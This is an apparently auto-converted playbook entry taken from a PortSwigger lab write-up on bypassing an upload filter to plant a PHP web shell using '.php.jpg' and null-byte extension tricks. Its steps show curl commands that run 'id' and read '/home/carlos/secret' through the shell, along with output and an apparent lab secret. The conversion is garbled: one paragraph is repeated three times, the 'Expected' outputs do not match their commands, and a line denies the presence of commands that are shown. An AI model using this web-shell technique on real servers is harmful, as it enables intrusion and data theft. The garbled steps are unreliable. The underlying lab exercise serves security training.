---
id: challenge-web-shell-upload-via-obfuscated-file-extension-5e9d4b
name: Web shell upload via obfuscated file extension
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Web shell upload via obfuscated file extension! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [web shell upload via obfuscated file extension, file_upload, unknown, web, shell, upload, obfuscated, file, extension]
tools: [curl, file]
artifacts: [.jpg]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-9ded6c3e5903
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Web shell upload via obfuscated file extension

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-9ded6c3e5903.json` (`TECH-76641424C11DEB12`)
**Source validation:** `imported`

## When to use

- Web shell upload via obfuscated file extension
- file_upload
- Unknown

## Steps

### 1. Exploitation

Home page: Login as user wiener: In previous labs, we found the image upload function is vulnerable. We can try to upload a PHP web shell: However, it rejects because we're not uploading a jpg or png file. To bypass this, we can rename our web shell file to webshell.php.jpg: We successfully uploaded the PHP web shell! Let's verify does it work or not: Nope. How about using a null byte(%00) and append the .jpg extension? By doing that, the null byte will cancel out the .jpg extension. File upload

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities] └─# curl https://0a7200ad036e3545c4780f4d007600f9.web-security-academy.net/files/avatars/webshell.php --get --data-urlencode "cmd=id" uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)

### 2. Exploitation (command 2)

Home page: Login as user wiener: In previous labs, we found the image upload function is vulnerable. We can try to upload a PHP web shell: However, it rejects because we're not uploading a jpg or png file. To bypass this, we can rename our web shell file to webshell.php.jpg: We successfully uploaded the PHP web shell! Let's verify does it work or not: Nope. How about using a null byte(%00) and append the .jpg extension? By doing that, the null byte will cancel out the .jpg extension. File upload Documented artifact: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities] └─# curl https://0a7200ad036e3545c4780f4d007600f9.web-security-academy.net/files/avatars/webshell.php.jpg --get --data-urlencode "cmd=cat /home/carlos/secret"

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities] └─# curl https://0a7200ad036e3545c4780f4d007600f9.web-security-academy.net/files/avatars/webshell.php --get --data-urlencode "cmd=id" uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)

### 3. Exploitation (command 3)

Home page: Login as user wiener: In previous labs, we found the image upload function is vulnerable. We can try to upload a PHP web shell: However, it rejects because we're not uploading a jpg or png file. To bypass this, we can rename our web shell file to webshell.php.jpg: We successfully uploaded the PHP web shell! Let's verify does it work or not: Nope. How about using a null byte(%00) and append the .jpg extension? By doing that, the null byte will cancel out the .jpg extension. File upload Documented artifact: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities] └─# curl https://0a7200ad036e3545c4780f4d007600f9.web-security-academy.net/files/avatars/webshell.php --get --data-urlencode "cmd=cat /home/carlos/secret" FFNCTnwaWTITzEr6MKrDhRN5FfTAS3XV

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities] └─# curl https://0a7200ad036e3545c4780f4d007600f9.web-security-academy.net/files/avatars/webshell.php --get --data-urlencode "cmd=id" uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
